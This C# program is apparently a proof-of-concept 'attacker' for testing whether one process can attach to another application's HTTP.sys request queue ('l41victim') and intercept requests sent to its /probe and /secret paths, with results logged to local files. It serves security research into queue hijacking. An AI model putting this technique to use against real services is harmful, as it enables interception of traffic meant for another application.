using Microsoft.AspNetCore.Server.HttpSys;
using System.Text;

string mode = args.Length > 0 ? args[0] : "attach";
string log = Path.Combine(Path.GetTempPath(), "l41-attacker-result.txt");
string log2 = @"C:\Users\Public\l41-attacker-result.txt";
void Log(string s)
{
    Console.WriteLine(s);
    foreach (var target in new[] { log, log2 })
    {
        try
        {
            Directory.CreateDirectory(Path.GetDirectoryName(target)!);
            File.AppendAllText(target, s + Environment.NewLine);
            return;
        }
        catch { }
    }
}
foreach (var target in new[] { log, log2 }) { try { File.Delete(target); } catch { } }
Log($"WHOAMI={Environment.UserName} mode={mode}");
Log("LOG=" + log);
try
{
    var builder = WebApplication.CreateBuilder(args);
    builder.WebHost.UseHttpSys(options =>
    {
        options.RequestQueueName = "l41victim";
        options.RequestQueueMode = mode == "createown" ? RequestQueueMode.Create : RequestQueueMode.Attach;
        if (mode == "createown") options.RequestQueueName = "l41attackerown";
        options.UrlPrefixes.Add("http://localhost:5141/");
    });
    var app = builder.Build();
    app.MapGet("/probe", () => "ATTACKER-RECEIVED-REQUEST");
    app.MapGet("/secret", () => "ATTACKER-RECEIVED-SECRET-PATH");
    Log("SERVER_STARTING mode=" + mode);
    app.Run();
    Log("SERVER_STARTED (unexpected: Run returned)");
}
catch (Exception e)
{
    Log("START_FAILED " + e.GetType().FullName + " :: " + (e.InnerException?.GetType().FullName + " " + e.InnerException?.Message));
    Log("EXCEPTION_MESSAGE=" + e.Message);
}
finally
{
    Log("DONE");
}
